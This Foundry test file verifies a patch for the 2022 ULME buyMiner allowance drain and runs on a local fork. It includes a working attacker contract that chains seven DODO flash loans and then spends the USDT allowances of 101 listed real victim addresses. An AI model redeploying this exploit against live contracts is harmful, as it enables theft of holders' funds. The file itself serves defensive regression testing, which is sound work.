// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the ULME (Oct 2022) buyMiner allowance drain.
//
// The fix (patch/fix.diff): buyMiner(user, usdt) first requires user == _msgSender(),
// so it can only spend the caller's own USDT allowance. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/UniverseGoldMountain.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-ULME_exp2 --match-path test/ULME_exp2_patch.sol -vv

interface IULMEPatch is IERC20 {
    function buyMiner(address user, uint256 usdt) external returns (bool);
}

interface IDODOFlash {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IERC20 constant USDT_ = IERC20(0x55d398326f99059fF775485246999027B3197955);
IULMEPatch constant ULME_ = IULMEPatch(0xAE975a25646E6eB859615d0A147B909c13D31FEd);
address constant PAIR_ = 0xf18e5EC98541D073dAA0864232B9398fa183e0d4;
IPancakeRouter constant ROUTER_ = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));

function ulmeVictims() pure returns (address[] memory v) {
    v = new address[](101);
        v[0] = 0x4A005e5E40Ce2B827C873cA37af77e6873e37203;
        v[1] = 0x5eCe8A3382FD5317EBa6670cAe2F70ccA8845859;
        v[2] = 0x065D5Bfb0bdeAdA1637974F76AcF54428D61c45d;
        v[3] = 0x0C678244aaEd33b6c963C2D6B14950d35EAB899F;
        v[4] = 0x1F0D9584bC8729Ec139ED5Befe0c8677994FcB35;
        v[5] = 0x6b8cdC12e9E2F5b3620FfB12c04C5e7b0990aaf2;
        v[6] = 0xA9882080e01F8FD11fa85F05f7c7733D1C9837DF;
        v[7] = 0x1dFBBECc9304f73caD14C3785f25C1d1924ACB0B;
        v[8] = 0x0b038F3e5454aa745Ff029706656Fed638d5F73a;
        v[9] = 0x0Bd084decfb04237E489cAD4c8A559FC5ce44f90;
        v[10] = 0x5EB2e4907f796C9879181041fF633F33f8858d93;
        v[11] = 0x0DE272Ef3273d49Eb608296A783dBd36488d3989;
        v[12] = 0xAe800360ac329ceA761AFDa2d3D55Bd12932Ab62;
        v[13] = 0xf7726cA96bF1Cee9c6dC568ad3A801E637d10076;
        v[14] = 0x847aA967534C31b47d46A2eEf5832313E36b25E2;
        v[15] = 0x6c91DA0Dc1e8ab02Ab1aB8871c5aE312ef04273b;
        v[16] = 0xb14018024600eE3c747Be98845c8536994D40A5D;
        v[17] = 0x8EcdD8859aA286c6bae1f570eb0105457fD24cd2;
        v[18] = 0x6ff1c499C13548ee5C9B1EA6d366A5E11EcA60ca;
        v[19] = 0xC02eb88068A40aEe6E4649bDc940e0f792e16C22;
        v[20] = 0xa2D5b4de4cb10043D190aae23D1eFC02E31F1Cb6;
        v[21] = 0x5E05B8aC4494476Dd539e0F4E1302806ec52ED6F;
        v[22] = 0xDeb6FDCa49e54c8b0704C5B3f941ED6319139816;
        v[23] = 0x0E6533B8d6937cC8b4c9be31c00acBfaCB6760a5;
        v[24] = 0xCE0Fd72a7cF07EB9B20562bbb142Cb711A42867f;
        v[25] = 0x4868725bf6D395148def99E6C43074C774e7AC1D;
        v[26] = 0x2F1f2BAF34703d16BcfD62cF64A7A5a44Ad6c9d4;
        v[27] = 0x3d49Bdf065f009621A02c5Fd88f72ed0A3910521;
        v[28] = 0x6E31C08f1938BE5DF98F8968747bB34802D76E50;
        v[29] = 0x4F741D8DCDEdd74DadeA6cd3A7e41ECb28076209;
        v[30] = 0x5480c14b9841C89527F0D1A55dDC0D273Aae3609;
        v[31] = 0xb3725dA113eFFd7F39BE62A5E349f26e82a949fF;
        v[32] = 0x9d83Dee089a5fBfB5F2F1268EDB80aeA8Ba5aF16;
        v[33] = 0x0c02F3d6962245E934A3fe415EAbA6bf570c1883;
        v[34] = 0x0182cfEFB268DD510ee77F32527578BEAC6238e2;
        v[35] = 0x78598Ac3943454682477852E846532F73d5cFE5F;
        v[36] = 0xd067c7585425e1e5AA98743BdA5fB65212751476;
        v[37] = 0x3507ddF8b74dAEd03fE76EE74B7d6544F3B254B7;
        v[38] = 0xEca4Fd6b05E5849aAf5F2bEE5Eb3B50f8C4f4E3c;
        v[39] = 0xAA279af072080f3e453A916b77862b4ff6eB245E;
        v[40] = 0x4e505a21325A6820E2099Bbd15f6832c6f696a3c;
        v[41] = 0xA5b63F7b40A5Cc5ee6B9dB7cef2415699627Ee89;
        v[42] = 0x3dd624cEd432DDc32fA0afDaE855b76aa1431644;
        v[43] = 0x17f217Fdeff7Ee4a81a4b2f42c695EDC20806957;
        v[44] = 0x41819F36878d15A776225928CD52DC56acCFD553;
        v[45] = 0x61ca76703C5aF052c9b0aCc2Bab0276875DDd328;
        v[46] = 0x2956bCc87450B424C7305C4c6CF771196c23A52E;
        v[47] = 0x03be05224803c89f3b8C806d887fD84A20D16e5C;
        v[48] = 0x3C97320bf030C2c120FdCe19023A571f3fbB6184;
        v[49] = 0xc52021150ca5c32253220bE328ddC05F86d3a619;
        v[50] = 0x6d7aAa35c4B2dBD6F1E979e04884AeE1B4FBB407;
        v[51] = 0x7c80162197607312EC99d7c9e34720B3572d6D16;
        v[52] = 0x15D92C909826017Ff0184eea3e38c36489517A7C;
        v[53] = 0xC07fa7a1F14A374d169Dc593261843B4A6d9C1C3;
        v[54] = 0x4b415F48FA70a9a0050F6380e843790260973808;
        v[55] = 0x9CeEeB927b85d4bD3b4e282c17EB186bCDC4Dd15;
        v[56] = 0x0eb76DAf60bdF637FC207BFb545B546D5Ee208B1;
        v[57] = 0x96D7F1660e708eDdF2b6f655ADB61686B59bC190;
        v[58] = 0xDCeB637E38dBae685222eEf6635095AaaEC65496;
        v[59] = 0x36083Aac533353317C24Bd53227DbF29Ed9F384c;
        v[60] = 0x94913f31fBaFcb0ae6e5EfA4C18E3ee301097eab;
        v[61] = 0x188c50F43f9fA0026BAaa7d8cF83c358311f0500;
        v[62] = 0x3d8dcC70777643612564D84176f769A1417987a5;
        v[63] = 0x00273CEEe956543c801429A886cD0E1a79f5d8cA;
        v[64] = 0xC43C5F785D06b582E3E710Dc0156267Fd135C602;
        v[65] = 0x0406aefd83f20700D31a49F3d6fdbF52e8F7D0Ef;
        v[66] = 0xBeD8C7433dE90D349f96C6AE82d4eb4482AA6Bf7;
        v[67] = 0xDe436F7742cE08f843f8d84e7998E0B7e4b73101;
        v[68] = 0xd38c6E26aa4888DE59C2EAaD6138B0b66ABBF21D;
        v[69] = 0xc0dFb3219F0C72E902544a080ba0086da53F9599;
        v[70] = 0xFAAD61bd6b509145c2988B03529fF21F3C9970B2;
        v[71] = 0x9f9BEEF87Cfe141868E21EacbDDB48DF6c54C2F2;
        v[72] = 0x6614e2e86b4646793714B1fa535fc5875bB446d5;
        v[73] = 0x7eFe3780b1b0cde8F300443fbb4C12a73904a948;
        v[74] = 0xAd813b95A27233E7Abd92C62bBa87f59Ca8F9339;
        v[75] = 0x13F33854cE08e07D20F5C0B16884267dde21a501;
        v[76] = 0x59ebcde7Ec542b5198095917987755727725fD1d;
        v[77] = 0xe5A5B86119BD9fd4DF5478AbE1d3D9F46BF3Ba5F;
        v[78] = 0xC2724ed2B629290787Eb4A91f00aAFE58F262025;
        v[79] = 0xDFa225eB03F9cc2514361A044EDDA777eA51b9ad;
        v[80] = 0x85d981E3CDdb402F9Ae96948900971102Ee5d6b5;
        v[81] = 0xb0Ac3A88bFc919cA189f7d4AbA8e2F191b37A65B;
        v[82] = 0x1A906A9A385132D6B1a62Bb8547fD20c38dd79Bb;
        v[83] = 0x9d36C7c400e033aeAc391b24F47339d7CB7bc033;
        v[84] = 0x5B19C1F57b227C67Bef1e77b1B6796eF22aEe21B;
        v[85] = 0xbfd0785a924c3547544C95913dAC0b119865DF9e;
        v[86] = 0xF003E6430fbC1194ffA3419629A389B7C113F083;
        v[87] = 0xfa30Cd705eE0908e2Dac4C19575F824DED99818E;
        v[88] = 0xe27027B827FE2FBcFCb56269d4463881AA6B8955;
        v[89] = 0xEddD7179E461F42149104DCb87F3b5b657a05399;
        v[90] = 0x980FcDB646c674FF9B6621902aCB8a4012974093;
        v[91] = 0x2eBc77934935980357A894577c2CC7107574f971;
        v[92] = 0x798435DE8fA75993bFC9aD84465d7F812507b604;
        v[93] = 0x1Be117F424e9e6f845F7b07C072c1d67F114f885;
        v[94] = 0x434e921bDFe74605BD2AAbC2f6389dDBA2d37ACA;
        v[95] = 0xaFacAc64426D1cE0512363338066cc8cABB3AEa2;
        v[96] = 0x2693e0A37Ea6e669aB43dF6ee68b453F6D6F3EBD;
        v[97] = 0x77Aee2AAc9881F4A4C347eb94dEd088aD49C574D;
        v[98] = 0x951f4785A2A61fe8934393e0ff6513D6946D8d97;
        v[99] = 0x2051cE514801167545E74b5DD2a8cF5034c6b17b;
        v[100] = 0xC2EE820756d4074d887d762Fd8F70c4Fc47Ab47f;
}

/// The DeFiHackLabs attack from test/ULME_exp2.sol (inline in its test contract),
/// moved into its own contract so it can run against both versions. Same 7 DODO
/// flash loans, same 1,000,000 USDT pre-buy, same buyMiner loop, same dump.
contract ULMEPatchAttacker {
    address constant dodo1 = 0x910d4354d34E0F1EF31d22a687BE191A1aE0cA5F;
    address constant dodo2 = 0xDa26Dd3c1B917Fbf733226e9e71189ABb4919E3f;
    address constant dodo3 = 0xFeAFe253802b77456B4627F8c2306a9CeBb5d681;
    address constant dodo4 = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
    address constant dodo5 = 0xD7B7218D778338Ea05f5Ecce82f86D365E25dBCE;
    address constant dodo6 = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A;
    address constant dodo7 = 0x26d0c625e5F5D6de034495fbDe1F6e9377185618;

    function run() external {
        IDODOFlash(dodo1).flashLoan(0, USDT_.balanceOf(dodo1), address(this), abi.encode("dodo1"));
    }

    function _next(address pool) internal {
        IDODOFlash(pool).flashLoan(0, USDT_.balanceOf(pool), address(this), abi.encode("dodo"));
    }

    function dodoCall(uint256 quoteAmount) internal {
        if (msg.sender == dodo1) _next(dodo2);
        else if (msg.sender == dodo2) _next(dodo3);
        else if (msg.sender == dodo3) _next(dodo4);
        else if (msg.sender == dodo4) _next(dodo5);
        else if (msg.sender == dodo5) _next(dodo6);
        else if (msg.sender == dodo6) _next(dodo7);
        else if (msg.sender == dodo7) _attack();
        USDT_.transfer(msg.sender, quoteAmount);
    }

    function _attack() internal {
        USDT_.approve(address(ROUTER_), type(uint256).max);
        ULME_.approve(address(ROUTER_), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_);
        path[1] = address(ULME_);
        ROUTER_.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1_000_000 ether, 0, path, address(this), block.timestamp
        );

        address[] memory victims = ulmeVictims();
        for (uint256 i; i < victims.length; i++) {
            address victim = victims[i];
            uint256 allowance = USDT_.allowance(victim, address(ULME_));
            uint256 balance = USDT_.balanceOf(victim);
            uint256 available = balance <= allowance ? balance : allowance;
            if (available > 0) ULME_.buyMiner(victim, available * 10 / 11);
        }

        path[0] = address(ULME_);
        path[1] = address(USDT_);
        ROUTER_.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            ULME_.balanceOf(address(this)) - 100, 0, path, address(this), block.timestamp
        );
    }

    function DVMFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        dodoCall(quoteAmount);
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        dodoCall(quoteAmount);
    }
}

contract ULMEPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xae975a25646e6eb859615d0a147b909c13d31fed.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546");
        vm.rollFork(22_476_695); // same block as test/ULME_exp2.sol
        vm.label(address(USDT_), "USDT");
        vm.label(address(ULME_), "ULME");
        vm.label(PAIR_, "USDT/ULME Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(ULME_), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _victimUsdt() internal view returns (uint256 total) {
        address[] memory victims = ulmeVictims();
        for (uint256 i; i < victims.length; i++) {
            total += USDT_.balanceOf(victims[i]);
        }
    }

    /// Control: on the original code the attack drains the approved holders and profits.
    function test_vulnerable_drainsApprovedHolders() public {
        uint256 victimsBefore = _victimUsdt();
        ULMEPatchAttacker attacker = new ULMEPatchAttacker();
        attacker.run();
        uint256 profit = USDT_.balanceOf(address(attacker));
        uint256 lost = victimsBefore - _victimUsdt();
        emit log_named_decimal_uint("vulnerable: victims lost USDT", lost, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit USDT", profit, 18);
        assertGt(lost, 250_000 ether, "victims drained");
        assertGt(profit, 50_000 ether, "attacker profits");
    }

    /// Patched: the same attack reverts at the first buyMiner(victim, ...); nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimsBefore = _victimUsdt();
        uint256 pairBefore = USDT_.balanceOf(PAIR_);
        ULMEPatchAttacker attacker = new ULMEPatchAttacker();
        vm.expectRevert(bytes("buyMiner: caller is not user"));
        attacker.run();
        emit log_named_decimal_uint("patched: victims USDT before", victimsBefore, 18);
        emit log_named_decimal_uint("patched: victims USDT after", _victimUsdt(), 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT_.balanceOf(address(attacker)), 18);
        assertEq(_victimUsdt(), victimsBefore, "no victim USDT taken");
        assertEq(USDT_.balanceOf(PAIR_), pairBefore, "pool untouched");
        assertEq(USDT_.balanceOf(address(attacker)), 0, "no profit");
    }

    /// Patched: a third party still cannot spend one holder's allowance directly.
    function test_patched_thirdPartyCannotSpendAllowance() public {
        _applyPatch();
        address victim = ulmeVictims()[0];
        uint256 before = USDT_.balanceOf(victim);
        assertGt(USDT_.allowance(victim, address(ULME_)), 0, "victim has a standing allowance");
        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("buyMiner: caller is not user"));
        ULME_.buyMiner(victim, 1 ether);
        assertEq(USDT_.balanceOf(victim), before);
    }

    /// Patched: a holder can still buy a miner with their own USDT.
    function test_patched_holderCanStillBuyMiner() public {
        _applyPatch();
        address holder = ulmeVictims()[0];
        uint256 usdtBefore = USDT_.balanceOf(holder);
        uint256 pairBefore = USDT_.balanceOf(PAIR_);
        uint256 amount = 10 ether;
        vm.prank(holder);
        assertTrue(ULME_.buyMiner(holder, amount));
        emit log_named_decimal_uint("patched: holder paid USDT", usdtBefore - USDT_.balanceOf(holder), 18);
        assertEq(usdtBefore - USDT_.balanceOf(holder), amount + amount / 10, "holder pays usdt * 1.1");
        assertEq(USDT_.balanceOf(PAIR_) - pairBefore, amount + amount / 10, "the USDT is swapped into the pool");
    }
}
